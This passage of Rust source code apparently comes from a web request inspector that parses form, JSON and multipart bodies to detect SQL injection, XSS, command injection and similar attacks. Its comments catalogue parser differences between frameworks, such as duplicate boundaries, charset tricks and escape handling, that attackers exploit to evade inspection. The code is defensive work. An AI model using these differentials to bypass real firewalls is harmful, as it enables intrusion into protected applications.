        let (kind, options) = content_type.split_once(';').unwrap_or((content_type, ""));
        // The type ends where PHP ends it: `application/json,x` is JSON to
        // an application, and so it is here.
        let kind = kind.trim_start();
        let kind = kind.split([',', ' ', '\t']).next().unwrap_or(kind);
        let kind = kind.to_ascii_lowercase();
        let options: Vec<(&str, &str)> = options_of(options).collect();
        // In UTF-16 every other byte of a value is a NUL, and nothing is
        // found in it; a character set said twice is read either way.
        self.doubtful |= hides_ascii(std::iter::once(content_type.as_bytes()));
        let kind = match kind.as_str() {
            "application/x-www-form-urlencoded" => Body::Form,
            "application/json" => Body::Json,
            kind if kind.ends_with("+json") => Body::Json,
            "multipart/form-data" => {
                // The first and the last `boundary` option, which is what
                // Go and Werkzeug take, and what PHP takes. Each is read;
                // more than one is doubtful.
                let exact: Vec<&str> = (options.iter())
                    .filter(|(name, _)| name.trim().eq_ignore_ascii_case("boundary"))
                    .map(|(_, value)| *value)
                    .collect();
                let mut boundaries: Vec<&str> = Vec::new();
                let all = [
                    exact.first().copied(),
                    exact.last().copied(),
                    php_boundary(content_type),
                ];
                for boundary in all.into_iter().flatten() {
                    if !boundary.is_empty() && !boundaries.contains(&boundary) {
                        boundaries.push(boundary);
                    }
                }
                // Go puts together `boundary*0=` and `boundary*1=`, and
                // undoes `boundary*=UTF-8''…`.
                let pieces = (options.iter())
                    .any(|(name, _)| name.trim().to_ascii_lowercase().starts_with("boundary*"));
                self.doubtful |= boundaries.len() > 1 || exact.len() > 1 || pieces;
                // A backslash in quotes takes the next character as it
                // is: to Go before one of the specials (`boundary="a\@b"`
                // is `a@b`), by the RFC before any; python-multipart
                // undoes `\\` and then `\"`, one after the other. To others
                // it is a backslash. Each reading is one to read the body
                // by. They are made of the last option, which
                // python-multipart takes, and of the first, which busboy
                // takes; PHP reads its own as written. Three as written and
                // three readings of each of the two are the most there
                // can be, and all are read.
                let undone = |boundary: &str, taken: fn(char) -> bool| -> String {
                    let mut out = String::with_capacity(boundary.len());
                    let mut chars = boundary.chars().peekable();
                    while let Some(c) = chars.next() {
                        match chars.peek() {
                            Some(next) if c == '\\' && taken(*next) => {
                                out.push(*next);
                                chars.next();
                            }
                            _ => out.push(c),
                        }
                    }
                    out
                };
                let mut plain: Vec<String> = Vec::new();
                let escaped = [exact.last().copied(), exact.first().copied()];
                for boundary in escaped.into_iter().flatten().filter(|b| b.contains('\\')) {
                    let readings = [
                        boundary.replace("\\\\", "\\").replace("\\\"", "\""),
                        undone(boundary, |c| "()<>@,;:\\\"/[]?=".contains(c)),
                        undone(boundary, |_| true),
                    ];
                    for read in readings {
                        if read != *boundary && !plain.contains(&read) {
                            plain.push(read);
                        }
                    }
                }
                self.doubtful |= !plain.is_empty();
                for boundary in boundaries {
                    self.push(Body::Multipart(boundary.to_string()));
                }
                for boundary in plain {
                    if !boundary.is_empty() {
                        self.push(Body::Multipart(boundary));
                    }
                }
                return;
            }
            _ => return,
        };
        self.push(kind);
    }

    fn push(&mut self, kind: Body) {
        // Each kind is a pass over the body: a request does not get to ask
        // for many boundaries. A form and JSON always fit.
        let boundaries = (self.kinds.iter())
            .filter(|kind| matches!(kind, Body::Multipart(_)))
            .count();
        if self.kinds.contains(&kind) {
        } else if matches!(kind, Body::Multipart(_)) && boundaries >= MOST_BOUNDARIES {
            self.doubtful = true;
        } else {
            self.kinds.push(kind);
        }
    }

    /// Looks at a body as each kind it may be.
    pub fn inspect(&self, body: &[u8]) -> InBody {
        if self.other {
            // In UTF-16 with the low byte first, such JSON begins with `{`
            // as it does in UTF-8: it is told first.
            if !self.binary && wide_json(body) {
                return InBody {
                    wide: true,
                    ..InBody::default()
                };
            }
            let Some(kind) = told_by_itself(body) else {
                return InBody::default();
            };
            let body = body.strip_prefix(BYTE_ORDER).unwrap_or(body);
            let mut found = match kind {
                // As far as it is JSON, and no further: what begins as
                // JSON does and is none is text, which is not read. What
                // goes wrong where an application reads on (a number too
                // large for this one, deeper than this one goes) is JSON
                // to it: it is looked at as it is.
                Body::Json => {
                    let mut looker = Looker {
                        sql: sql::Scratch::whole(),
                        ..Looker::default()
                    };
                    if json(body, &mut looker) == Json::Part(true) {
                        looker.look(body, Field::Is("(body)"));
                        let plain = unescaped(body);
                        if *plain != *body {
                            looker.look(&plain, Field::Is("(body)"));
                        }
                    }
                    looker.found
                }
                kind => inspect_body_once(&kind, body, &mut false),
            };
            // Nothing said how it is read, so nothing is read otherwise.
            found.unread = false;
            return found;
        }
        let mut found = InBody {
            unread: self.doubtful,
            wide: self.json() > 0 && wide(body).is_some(),
            ..InBody::default()
        };
        // A form in parts with no part is looked at as it is, once,
        // however many boundaries find none in it.
        let mut whole = false;
        for kind in &self.kinds {
            let more = inspect_body_once(kind, body, &mut whole);
            found.unread |= more.unread && !(self.lenient && *kind == Body::Json);
            found.and(more);
        }
        // What begins as JSON under a type that says a form: an application
        // that reads JSON whatever the type says (Go's `json.NewDecoder`,
        // Express with `type: '*/*'`, Flask with `force=True`) reads it as
        // JSON, where `\u0027` is a quote. It is read so too. That it may
        // not parse says nothing: it was not said to be JSON.
        if self.json() == 0 && matches!(told_by_itself(body), Some(Body::Json)) {
            found.and(inspect_body_once(&Body::Json, body, &mut whole));
        }
        found
    }
}

/// The mark of the byte order that UTF-8 text may begin with.
const BYTE_ORDER: &[u8] = b"\xEF\xBB\xBF";

/// What a body is that does not say, or says something else: JSON where it
/// begins as an object or a list does, and a form where it has a `=` and
/// neither a blank nor a control character, as a client writes one. What
/// has a blank in it is text, or XML, and is not read: so an application
/// that takes a form out of text is not covered.
fn told_by_itself(body: &[u8]) -> Option<Body> {
    let text = body.strip_prefix(BYTE_ORDER).unwrap_or(body).trim_ascii();
    match text.first()? {
        b'{' | b'[' => Some(Body::Json),
        _ => {
            let written = |b: &u8| *b > b' ' && *b != 0x7f;
            let form = text.iter().all(written) && text.contains(&b'=');
            form.then_some(Body::Form)
        }
    }
}

/// The most boundaries a body is read with.
const MOST_BOUNDARIES: usize = 9;

/// The boundary as PHP takes it: after the first `boundary` anywhere in
/// the type (in its case, or else in any case) and the `=` after that; to
/// the next `"` if it starts with one, and else to a `,` or a `;`.
fn php_boundary(content_type: &str) -> Option<&str> {
    let at = (content_type.find("boundary"))
        .or_else(|| content_type.to_ascii_lowercase().find("boundary"))?;
    let rest = &content_type[at..];
    let rest = &rest[rest.find('=')? + 1..];
    match rest.strip_prefix('"') {
        Some(quoted) => quoted.split_once('"').map(|(boundary, _)| boundary),
        None => rest.split([',', ';']).next(),
    }
}

/// The `name=value` options after a type or a disposition, split at the
/// `;` that are not in quotes, with each value's quotes taken off. The
/// name is as it was written, blanks and all.
fn options_of(text: &str) -> impl Iterator<Item = (&str, &str)> {
    segments(text).filter_map(|option| {
        let (name, value) = option.split_once('=')?;
        let value = value.trim();
        let value = (value.strip_prefix('"').and_then(|v| v.strip_suffix('"'))).unwrap_or(value);
        Some((name, value))
    })
}

/// The pieces of a type or a disposition, split at the `;` that are not
/// in quotes, as they are written.
fn segments(text: &str) -> impl Iterator<Item = &str> {
    let (mut quoted, mut escaped) = (false, false);
    text.split(move |c: char| {
        let at = match c {
            _ if escaped => false,
            '\\' if quoted => {
                escaped = true;
                return false;
            }
            '"' => {
                quoted = !quoted;
                false
            }
            ';' => !quoted,
            _ => false,
        };
        escaped = false;
        at
    })
}

/// Whether a byte may be in a token of HTTP: a name or a value unquoted.
fn tchar(byte: u8) -> bool {
    byte.is_ascii_alphanumeric() || b"!#$%&'*+-.^_`|~".contains(&byte)
}

/// Whether text in this character set writes what ASCII has as ASCII
/// does, so that it is read here as the application reads it. Nearly all
/// that are in use do, and only those known to are taken for it: a list of
/// the others misses their aliases (`utf_16`, `u16`, `csibm037`), and a
/// set that shifts, as ISO-2022-JP does, writes other letters in ASCII's
/// bytes.
fn ascii_based(charset: &str) -> bool {
    const KNOWN: [&str; 45] = [
        "utf8",
        "usascii",
        "ascii",
        "iso8859",
        "csisolatin",
        "latin",
        "windows125",
        "cp125",
        "koi8",
        "gbk",
        "xgbk",
        "gb2312",
        "gb18030",
        "csgb2312",
        "big5",
        "csbig5",
        "shiftjis",
        "sjis",
        "xsjis",
        "csshiftjis",
        "mskanji",
        "cp932",
        "windows31j",
        "euc",
        "xeuc",
        "cseuc",
        "tis620",
        "windows874",
        "cp874",
        "cp936",
        "cp949",
        "cp950",
        "windows936",
        "windows949",
        "windows950",
        "xwindows949",
        "ms949",
        "uhc",
        "ksc5601",
        "csksc5601",
        "cp437",
        "cp850",
        "cp852",
        "cp866",
        "macintosh",
    ];
    const EXACT: [&str; 11] = [
        // Bytes as they are, which `file -i` and PHP's finfo say of what
        // is no text.
        "binary",
        "ibm437",
        "ibm850",
        "ibm852",
        "ibm866",
        "xmacroman",
        "csutf8",
        "unicode11utf8",
        "u8",
        "ansix341968",
        "csascii",
    ];
    let name: String = (charset.trim().trim_matches('"').chars())
        .filter(|c| !matches!(c, '-' | '_' | ' ' | '.' | ':'))
        .map(|c| c.to_ascii_lowercase())
        .collect();
    name.is_empty()
        || EXACT.contains(&name.as_str())
        || KNOWN.iter().any(|known| name.starts_with(known))
}

/// Whether a body of these `Content-Type`s is in a character set that does
/// not write ASCII as ASCII, or says its character set more than once,
/// whatever the type: an application may read the body as JSON or a form
/// all the same, and decode it first.
///
/// Each `charset` in the text is taken, wherever it is: how a type is
/// split into options is not the same everywhere (Python's splits at a `;`
/// after an escaped `"` outside quotes, and Django takes `charset*=` for
/// `charset=`), and none of them has a `charset` this misses. One given as
/// `charset*=`, which no client sends that has nothing to hide, hides it.
pub fn hides_ascii<'a>(types: impl IntoIterator<Item = &'a [u8]>) -> bool {
    const NAME: &[u8] = b"charset";
    let mut charsets = 0;
    for kind in types {
        let kind = kind.to_ascii_lowercase();
        let mut from = 0;
        while let Some(at) = (kind[from..].windows(NAME.len())).position(|w| w == NAME) {
            from += at + NAME.len();
            let rest = kind[from..].trim_ascii_start();
            let (starred, rest) = match rest.strip_prefix(b"*") {
                Some(rest) => (true, rest.trim_ascii_start()),
                None => (false, rest),
            };
            let Some(value) = rest.strip_prefix(b"=") else {
                continue;
            };
            charsets += 1;
            let value = value.trim_ascii_start();
            let value = value.strip_prefix(b"\"").unwrap_or(value);
            let end = (value.iter())
                .position(|b| b";,\"' \t\\".contains(b))
                .unwrap_or(value.len());
            let set = String::from_utf8_lossy(&value[..end]);
            if starred || charsets > 1 || !ascii_based(&set) {
                return true;
            }
        }
    }
    false
}

/// Whether a body of this type is known to be no text: such a body is
/// sent compressed by clients that have nothing to hide (Prometheus's
/// `remote_write`, OpenTelemetry's protobuf, Sentry's envelopes), and what
/// it begins with says nothing. Only a short list: an application that
/// reads any type as JSON (Express with `type: '*/*'`, Flask with
/// `force=True`) unpacks and decodes the others all the same.
pub fn binary(kind: &[u8]) -> bool {
    const BINARY: [&[u8]; 6] = [
        b"application/x-protobuf",
        b"application/protobuf",
        b"application/vnd.google.protobuf",
        b"application/octet-stream",
        b"application/x-sentry-envelope",
        b"application/x-snappy-framed",
    ];
    let kind = kind.trim_ascii();
    let kind = kind
        .split(|b| *b == b';')
        .next()
        .unwrap_or(kind)
        .trim_ascii_end();
    BINARY.iter().any(|known| kind.eq_ignore_ascii_case(known))
        || kind.len() >= 16 && kind[..16].eq_ignore_ascii_case(b"application/grpc")
}

/// How JSON is written that is in UTF-16 or UTF-32, as an application
/// tells it by its first bytes, as RFC 4627 had it and Python's `json`
/// still does: the bytes of a unit, whether the first is the high one, and
/// how many bytes of a mark of the byte order come first. None for UTF-8.
fn wide(body: &[u8]) -> Option<(usize, bool, usize)> {
    match body {
        [0, 0, 0xFE, 0xFF, ..] => Some((4, true, 4)),
        [0xFF, 0xFE, 0, 0, ..] => Some((4, false, 4)),
        [0xFE, 0xFF, ..] => Some((2, true, 2)),
        [0xFF, 0xFE, ..] => Some((2, false, 2)),
        [0, b, ..] if body.len() >= 4 => Some(if *b != 0 { (2, true, 0) } else { (4, true, 0) }),
        [_, 0, c, d, ..] => Some(if *c != 0 || *d != 0 {
            (2, false, 0)
        } else {
            (4, false, 0)
        }),
        [0, _] => Some((2, true, 0)),
        [_, 0] => Some((2, false, 0)),
        _ => None,
    }
}

/// Whether a body that says nothing of its type is JSON in UTF-16 or
/// UTF-32: it begins, past blanks, with `{` or `[` in units that wide.
/// Other bytes that begin with a NUL are no text, and are no JSON.
fn wide_json(body: &[u8]) -> bool {
    let Some((width, high_first, mark)) = wide(body) else {
        return false;
    };
    let units = body[mark..].chunks_exact(width).map(|unit| {
        let unit = unit.iter().map(|b| u32::from(*b));
        match high_first {
            true => unit.fold(0, |n, b| n << 8 | b),
            false => unit.rev().fold(0, |n, b| n << 8 | b),
        }
    });
    let mut units = units.skip_while(|unit| [0x20, 0x09, 0x0A, 0x0D].contains(unit));
    matches!(units.next(), Some(0x7B | 0x5B))
}

/// What was found in a body: the field each finding was in.
#[derive(Debug, Default, PartialEq, Eq)]
pub struct InBody {
    pub sql: Option<String>,
    pub xss: Option<String>,
    pub file: Option<String>,
    pub command: Option<String>,
    pub exploit: Option<String>,
    /// The body may be read otherwise by the application: JSON that does
    /// not parse, a form in parts with no part or with a part in an
    /// encoding of its own.
    pub unread: bool,
    /// The body is JSON in UTF-16 or UTF-32, which an application decodes
    /// without being told, and in which nothing is found here: as a type
    /// that says such a character set.
    pub wide: bool,
}

impl InBody {
    /// The field that a finding made in a value was in.
    pub fn field(&self, finding: Finding) -> Option<&str> {
        match finding {
            Finding::SqlInjection => self.sql.as_deref(),
            Finding::Xss => self.xss.as_deref(),
            Finding::FileInclusion => self.file.as_deref(),
            Finding::CommandInjection => self.command.as_deref(),
            Finding::Exploit => self.exploit.as_deref(),
            _ => None,
        }
    }

    fn field_mut(&mut self, finding: Finding) -> Option<&mut Option<String>> {
        Some(match finding {
            Finding::SqlInjection => &mut self.sql,
            Finding::Xss => &mut self.xss,
            Finding::FileInclusion => &mut self.file,
            Finding::CommandInjection => &mut self.command,
            Finding::Exploit => &mut self.exploit,
            _ => return None,
        })
    }

    /// The findings made in its values.
    pub fn in_values(&self) -> impl Iterator<Item = Finding> + '_ {
        (Finding::IN_VALUE.into_iter()).filter(|finding| self.field(*finding).is_some())
    }

    /// Adds what another reading of the same body found.
    fn and(&mut self, more: InBody) {
        let mut more = more;
        for finding in Finding::IN_VALUE {
            if let (Some(field), Some(other)) = (self.field_mut(finding), more.field_mut(finding))
                && field.is_none()
            {
                *field = other.take();
            }
        }
    }
}

/// The field a value is in: a name, or the key of an object that is being
/// read, by how deep that object is.
#[derive(Clone, Copy)]
enum Field<'a> {
    Is(&'a str),
    Key(usize),
}

/// Looks at the values of a body one after another. What it needs room
/// for is kept between them: a body may have thousands of values, and
/// asking the allocator for each would cost more than reading them.
#[derive(Default)]
struct Looker {
    found: InBody,
    /// The value being looked at, in lower case.
    lower: Vec<u8>,
    sql: sql::Scratch,
    /// The key being read in each object that is open, outermost first.
    keys: Vec<String>,
    /// Whether the body was looked at as it is, as a form in parts with no
    /// part.
    whole: bool,
    /// A value of a form as it is written and with what it says decoded
    /// again: see `written`.
    once: Vec<u8>,
    twice: Vec<u8>,
}

impl Looker {
    /// Looks at one value of a form, as it was sent: in both ways it may
    /// be read.
    fn look_written(&mut self, raw: &[u8], field: Field) {
        let mut once = std::mem::take(&mut self.once);
        let mut twice = std::mem::take(&mut self.twice);
        let again = written_into(raw, &mut once, &mut twice);
        self.look(&once, field);
        self.look_as_json(&once, field);
        if again {
            self.look(&twice, field);
            self.look_as_json(&twice, field);
        }
        (self.once, self.twice) = (once, twice);
    }

    /// Looks at one value as JSON, where it begins as JSON does: a field of
    /// a form that holds JSON, as GraphQL's `operations` and `variables`
    /// do, or a part that an application reads as an object. Its strings
    /// are looked at as they are once read, `\u0027` a quote; and where it
    /// is no JSON after all, the text with what it escapes written out.
    fn look_as_json(&mut self, text: &[u8], field: Field) {
        if !begins_as_json(text) {
            return;
        }
        if json(text, self) != Json::Whole {
            let plain = unescaped(text);
            if *plain != *text {
                self.look(&plain, field);
            }
        }
    }

    /// Looks at one value, already decoded.
    fn look(&mut self, text: &[u8], field: Field) {
        if self.found.in_values().count() == Finding::IN_VALUE.len() {
            return;
        }
        // Most values are a word, a number or an identifier. Nothing is
        // there to find in those, in either case of letter.
        if sql::plain(text) {
            return;
        }
        // Copied and put in lower case in one go, sixteen bytes or more at
        // a time: written so that the compiler can.
        self.lower.clear();
        self.lower.resize(text.len(), 0);
        for (lower, byte) in self.lower.iter_mut().zip(text) {
            *lower = byte | u8::from(byte.wrapping_sub(b'A') < 26) << 5;
        }
        for finding in Finding::IN_VALUE {
            let made = self.found.field(finding).is_none()
                && match finding {
                    Finding::SqlInjection => sql::injection_with(&self.lower, &mut self.sql),
                    finding => finding.is(&self.lower),
                };
            if made && let Some(found) = self.found.field_mut(finding) {
                *found = Some(match field {
                    Field::Is(name) => name.to_string(),
                    Field::Key(depth) => self.keys[depth].clone(),
                });
            }
        }
    }
}

/// Reads JSON as it goes by and looks at every string and every key,
/// without keeping any of it: a tree of the whole body costs several times
/// what looking at it does.
struct Walk<'a> {
    looker: &'a mut Looker,
    /// The depth of the object whose key this value is under, if any.
    under: Option<usize>,
    /// How many objects are open around this value.
    depth: usize,
}

impl<'de> serde::de::DeserializeSeed<'de> for Walk<'_> {
    type Value = ();

    fn deserialize<D: serde::Deserializer<'de>>(self, from: D) -> Result<(), D::Error> {
        from.deserialize_any(self)
    }
}

impl<'de> serde::de::Visitor<'de> for Walk<'_> {
    type Value = ();

    fn expecting(&self, f: &mut std::fmt::Formatter) -> std::fmt::Result {
        f.write_str("JSON")
    }

    fn visit_bool<E>(self, _: bool) -> Result<(), E> {
        Ok(())
    }

    fn visit_i64<E>(self, _: i64) -> Result<(), E> {
        Ok(())
    }

    fn visit_u64<E>(self, _: u64) -> Result<(), E> {
        Ok(())
    }

    fn visit_f64<E>(self, _: f64) -> Result<(), E> {
        Ok(())
    }

    fn visit_unit<E>(self) -> Result<(), E> {
        Ok(())
    }

    fn visit_str<E>(self, text: &str) -> Result<(), E> {
        let field = match self.under {
            Some(depth) => Field::Key(depth),
            None => Field::Is("(body)"),
        };
        self.looker.look(text.as_bytes(), field);
        Ok(())
    }

    fn visit_seq<A: serde::de::SeqAccess<'de>>(self, mut items: A) -> Result<(), A::Error> {
        // The items of a list are under the key the list is under.
        while items
            .next_element_seed(Walk {
                looker: &mut *self.looker,
                under: self.under,
                depth: self.depth,
            })?
            .is_some()
        {}
        Ok(())
    }

    fn visit_map<A: serde::de::MapAccess<'de>>(self, mut fields: A) -> Result<(), A::Error> {
        let depth = self.depth;
        if self.looker.keys.len() <= depth {
            self.looker.keys.push(String::new());
        }
        while fields
            .next_key_seed(Key(&mut self.looker.keys[depth]))?
            .is_some()
        {
            // Taken out for a moment, to be looked at like a value.
            let key = std::mem::take(&mut self.looker.keys[depth]);
            self.looker.look(key.as_bytes(), Field::Is("(name)"));
            self.looker.keys[depth] = key;
            fields.next_value_seed(Walk {
                looker: &mut *self.looker,
                under: Some(depth),
                depth: depth + 1,
            })?;
        }
        Ok(())
    }
}

/// How far a body was JSON.
#[derive(PartialEq)]
enum Json {
    /// One value and nothing after it.
    Whole,
    /// One value, and more behind it: records one to a line, or text.
    First,
    /// It went wrong inside the value, at what JavaScript and Python read
    /// past (`true`) or at what they do not.
    Part(bool),
}

/// Reads one JSON value and nothing after it, looking at its strings and
/// keys. Says how far that is what the body was.
fn walk<'de, R: serde_json::de::Read<'de>>(
    mut json: serde_json::Deserializer<R>,
    looker: &mut Looker,
    body: &[u8],
) -> Json {
    use serde::de::DeserializeSeed;
    let whole = Walk {
        looker,
        under: None,
        depth: 0,
    };
    match whole.deserialize(&mut json) {
        Ok(()) if json.end().is_ok() => Json::Whole,
        Ok(()) => Json::First,
        Err(error) => Json::Part(read_past(&error, body)),
    }
}

/// Whether an error of serde_json is one that JavaScript's `JSON.parse` and
/// Python's `json.loads` read past: a number too large, which is infinity
/// to them; lists and objects deeper than 128, which they go into; a half
/// of a character escaped alone (`\udc00`), which they keep; a string
/// that is not UTF-8, which Express reads with stand-ins; and `NaN` and
/// `Infinity`, which are numbers to Python. serde_json says which it was
/// only in words, and where.
fn read_past(error: &serde_json::Error, body: &[u8]) -> bool {
    let said = error.to_string();
    if said.starts_with("expected value") || said.starts_with("invalid number") {
        // Where it stopped: the line, and the byte on it, from 1. The
        // byte said is the last one read, or the one before it.
        let start = (body.split(|b| *b == b'\n'))
            .take(error.line().saturating_sub(1))
            .map(|line| line.len() + 1)
            .sum::<usize>();
        let at = start + error.column().saturating_sub(1);
        // The word as a value, with what ends a value behind it, which
        // is how Python reads on: `NaNoWriMo` and `[Infinity War]` are
        // none.
        let python = |from: usize| {
            let rest = body.get(from..).unwrap_or_default();
            [&b"NaN"[..], b"Infinity", b"-Infinity"].iter().any(|word| {
                rest.strip_prefix(*word).is_some_and(|after| {
                    let next = after.iter().find(|b| !b.is_ascii_whitespace());
                    matches!(next, Some(b',' | b']' | b'}'))
                })
            })
        };
        // Where it stopped is the word, or the `I` of `-Infinity`.
        return python(at) || python(at.saturating_sub(1));
    }
    [
        "number out of range",
        "recursion limit exceeded",
        "lone leading surrogate in hex escape",
        "unexpected end of hex escape",
        "invalid unicode code point",
    ]
    .iter()
    .any(|words| said.starts_with(words))
}

/// A key of an object, read into the room that the last one was in.
struct Key<'a>(&'a mut String);

impl<'de> serde::de::DeserializeSeed<'de> for Key<'_> {
    type Value = ();

    fn deserialize<D: serde::Deserializer<'de>>(self, from: D) -> Result<(), D::Error> {
        from.deserialize_str(self)
    }
}

impl serde::de::Visitor<'_> for Key<'_> {
    type Value = ();

    fn expecting(&self, f: &mut std::fmt::Formatter) -> std::fmt::Result {
        f.write_str("a key")
    }

    fn visit_str<E>(self, key: &str) -> Result<(), E> {
        self.0.clear();
        self.0.push_str(key);
        Ok(())
    }
}

/// Looks at the values in a body for what they would do to the SQL or the
/// page they may be put into.
#[cfg(test)]
pub fn inspect_body(kind: &Body, body: &[u8]) -> InBody {
    inspect_body_once(kind, body, &mut false)
}

/// The same. `whole` says whether the body was looked at as it is already,
/// as another kind, and is told when it is here.
fn inspect_body_once(kind: &Body, body: &[u8], whole: &mut bool) -> InBody {
    let mut looker = Looker {
        // A value of a body is read to its end: it is no longer than the
        // body, which is not long.
        sql: sql::Scratch::whole(),
        whole: *whole,
        ..Looker::default()
    };
    match kind {
        Body::Form => {
            for pair in body.split(|b| *b == b'&') {
                let at = pair.iter().position(|b| *b == b'=');
                let (name, value) = pair.split_at(at.unwrap_or(pair.len()));
                let value = value.strip_prefix(b"=").unwrap_or(value);
                // What is plain as it was sent needs no decoding to be so.
                if !sql::plain(value) {
                    let name = String::from_utf8_lossy(name);
                    looker.look_written(value, Field::Is(&name));
                }
                if !sql::plain(name) {
                    looker.look_written(name, Field::Is("(name)"));
                }
                // As in a query: a `;` as it is written cuts too.
                if memchr::memchr(b';', value).is_some() {
                    for piece in value.split(|b| *b == b';').skip(1) {
                        if let Some(at) = piece.iter().position(|b| *b == b'=')
                            && !sql::plain(&piece[at + 1..])
                        {
                            let name = String::from_utf8_lossy(&piece[..at]);
                            looker.look_written(&piece[at + 1..], Field::Is(&name));
                        }
                    }
                }
            }
        }
        Body::Json => {
            let read = json(body, &mut looker) == Json::Whole;
            // What does not parse here may still parse there: a number
            // too large for serde_json is infinity to JavaScript, Python and
            // PHP, which read on, and Python reads UTF-16. Besides what was
            // read before it went wrong, the text as it is, and with its
            // escapes undone as they would be; and it is said not to have
            // been read as the application may read it.
            if !read {
                looker.found.unread = true;
                looker.look(body, Field::Is("(body)"));
                let plain = unescaped(body);
                if *plain != *body {
                    looker.look(&plain, Field::Is("(body)"));
                }
            }
        }
        Body::Multipart(boundary) => multipart(body, boundary, &mut looker),
    }
    *whole = looker.whole;
    looker.found
}

/// Looks at every string and key of a body that is JSON, and says how far
/// that is what the body was.
fn json(body: &[u8], looker: &mut Looker) -> Json {
    // Whether the whole body is UTF-8 is found out once, which is far
    // quicker than for each string as it is read.
    match std::str::from_utf8(body) {
        Ok(text) => walk(serde_json::Deserializer::from_str(text), looker, body),
        Err(_) => walk(serde_json::Deserializer::from_slice(body), looker, body),
    }
}

/// JSON text with what its strings escape written out: `\u0027` as `'`.
/// An escape that is not one is left as it is.
fn unescaped(text: &[u8]) -> std::borrow::Cow<'_, [u8]> {
    if !text.contains(&b'\\') {
        return text.into();
    }
    let hex4 = |at: usize| {
        let digits = text.get(at..at + 4)?;
        if !digits.iter().all(u8::is_ascii_hexdigit) {
            return None;
        }
        let digits = std::str::from_utf8(digits).ok()?;
        u32::from_str_radix(digits, 16).ok()
    };
    let mut out = Vec::with_capacity(text.len());
    let mut i = 0;
    while i < text.len() {
        if text[i] != b'\\' {
            out.push(text[i]);
            i += 1;
            continue;
        }
        let simple = match text.get(i + 1) {
            Some(b'"') => Some(b'"'),
            Some(b'\\') => Some(b'\\'),
            Some(b'/') => Some(b'/'),
            Some(b'b') => Some(8),
            Some(b'f') => Some(12),
            Some(b'n') => Some(b'\n'),
            Some(b'r') => Some(b'\r'),
            Some(b't') => Some(b'\t'),
            _ => None,
        };
        if let Some(byte) = simple {
            out.push(byte);
            i += 2;
            continue;
        }
        let Some(unit) = (text.get(i + 1) == Some(&b'u'))
            .then(|| hex4(i + 2))
            .flatten()
        else {
            out.push(b'\\');
            i += 1;
            continue;
        };
        // Two halves of one character, or one half alone, which is no
        // character and is written as the one that stands for that.
        let low = (text.get(i + 6..i + 8) == Some(b"\\u".as_slice()))
            .then(|| hex4(i + 8))
            .flatten()
            .filter(|low| (0xDC00..0xE000).contains(low));
        let (code, length) = match (unit, low) {
            (0xD800..0xDC00, Some(low)) => (0x10000 + ((unit - 0xD800) << 10) + (low - 0xDC00), 12),
            _ => (unit, 6),
        };
        let character = char::from_u32(code).unwrap_or(char::REPLACEMENT_CHARACTER);
        out.extend_from_slice(character.encode_utf8(&mut [0; 4]).as_bytes());
        i += length;
    }
    out.into()
}

/// The fields of a form sent in parts. Files are not read, but what they
/// are called is.
fn multipart(body: &[u8], boundary: &str, found: &mut Looker) {
    let delimiter = [b"--", boundary.as_bytes()].concat();
    // A delimiter is one at the start of a line only: elsewhere it is part
    // of a value.
    let mut delimiters =
        memchr::memmem::find_iter(body, &delimiter).filter(|at| *at == 0 || body[at - 1] == b'\n');
    // What is before the first delimiter belongs to no part. A form with
    // none may be read as one all the same.
    let Some(first) = delimiters.next() else {
        found.found.unread = true;
        if !found.whole {
            found.whole = true;
            found.look(body, Field::Is("(body)"));
        }
        return;
    };
    // Before the first delimiter, and after the closing one, may be a form
    // to an application that takes another boundary: Go reads
    // `boundary="a\@b"` as `a@b`.
    let outside = |text: &[u8], found: &mut Looker| {
        if holds_form(text) {
            found.found.unread = true;
            found.look(text, Field::Is("(body)"));
        }
    };
    outside(&body[..first], found);
    // Every application takes a delimiter for one that comes first or
    // after a `\r\n`; some take one after a bare `\n` or `\r`, or with more
    // on its line, and some do not.
    let after_crlf = |at: usize| at == 0 || body[..at].ends_with(b"\r\n");
    let mut parts = Vec::new();
    let (mut from, mut plain) = (first + delimiter.len(), after_crlf(first));
    for at in delimiters {
        parts.push((plain, &body[from..at]));
        (from, plain) = (at + delimiter.len(), after_crlf(at));
    }
    // What is after the last one is `--` in a form that ends as it should;
    // in one that does not, it is a part that an application may read all
    // the same.
    if !body[from..].starts_with(b"--") {
        parts.push((plain, &body[from..]));
    } else {
        outside(&body[from..], found);
    }
    for (plain, part) in parts {
        let line = memchr::memchr(b'\n', part).map_or(part, |end| &part[..end]);
        let blanks = |rest: &[u8]| rest.iter().all(|b| matches!(b, b' ' | b'\t'));
        let plain = plain && line.strip_suffix(b"\r").is_some_and(blanks);
        // The head ends at a blank line, which some write with bare `\n`.
        let crlf = memchr::memmem::find(part, b"\n\r\n").map(|at| (at, 3));
        let lf = memchr::memmem::find(part, b"\n\n").map(|at| (at, 2));
        let Some((split, blank)) = [crlf, lf].into_iter().flatten().min() else {
            found.look(part, Field::Is("(body)"));
            continue;
        };
        let content = &part[split + blank..];
        // Nor is it plain if what it holds has the delimiter in it, which
        // some application may take for the start of another part. Nor if
        // its head ends at a blank line of a bare `\n`: to an application
        // that ends it at `\r\n\r\n` alone, as Django does, the head goes
        // on, and a second `Content-Disposition` below, with no file's
        // name, makes a field of what this took for a file (the review of
        // 2026-12-15).
        let plain = plain
            && blank == 3
            && plain_head(&part[..split + 1])
            && memchr::memmem::find(content, &delimiter).is_none();
        // A field is one only with a `Content-Disposition`. A file that has
        // one in it may hold a form of its own, with a boundary this did
        // not take: it is read, and may be read otherwise.
        let holds_form = holds_form(content);
        let content = (content.strip_suffix(b"\r\n"))
            .or_else(|| content.strip_suffix(b"\n"))
            .unwrap_or(content);
        let head = Head::of(&part[..split]);
        // A part sent in an encoding of its own is read as it is, and is
        // said not to be read as the application may.
        let coded = head.lines("content-transfer-encoding").any(|coding| {
            !["7bit", "8bit", "binary"].contains(&coding.trim().to_ascii_lowercase().as_str())
        });
        found.found.unread |= coded;
        let (name, file, sure) = head.disposition();
        // A field's name is looked at as the names of a form's fields are:
        // an application may put it into its SQL or its page, a file's too.
        if let Some(name) = name {
            found.look(name.as_bytes(), Field::Is("(name)"));
        }
        if let Some(file) = file {
            found.look(file.as_bytes(), Field::Is("(filename)"));
            found.found.unread |= holds_form;
        }
        // A file is not read where every application takes it for one.
        if !(file.is_some() && sure && plain && !holds_form) {
            found.look(content, Field::Is(name.unwrap_or("(body)")));
            found.look_as_json(content, Field::Is(name.unwrap_or("(body)")));
        }
    }
}

/// Whether text holds the head of a part of a form: a line that starts
/// with `Content-Disposition`, in any case, below a line that starts with
/// `--` and no blank line between. Code that sets the header does not.
